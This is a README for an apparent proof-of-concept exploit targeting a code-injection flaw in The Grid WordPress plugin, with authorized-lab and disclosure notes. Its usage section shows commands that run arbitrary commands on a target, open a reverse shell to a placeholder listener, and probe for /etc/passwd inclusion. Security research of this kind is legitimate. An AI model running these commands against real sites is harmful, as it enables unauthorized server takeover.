# The Grid WordPress PoC

Authorized-lab proof of concept for testing an unauthenticated code-injection path in vulnerable The Grid WordPress installations.

## Responsible use

Use only against systems you own or have explicit permission to test. Do not scan or exploit public targets. Coordinate disclosure with the vendor before testing or publishing against an unpatched product.

![PoC output](image.png)

## Setup

```bash
python3 -m pip install -r requirements.txt
```

## Usage

Check a lab target:

```bash
python3 poc.py http://127.0.0.1:8080
```

Run an authorized command:

```bash
python3 poc.py http://127.0.0.1:8080 -c id
```

The reverse-shell option requires an authorized lab listener:

```bash
python3 poc.py http://127.0.0.1:8080 --revshell LISTENER_IP 4444
```

## Notes

The vulnerability check tests whether the target can include `/etc/passwd`. A positive result alone does not guarantee that PHP code execution is enabled; server PHP configuration and plugin behavior also matter.

## License

Use, modification, and redistribution are permitted for authorized security research and educational lab work. No warranty is provided.
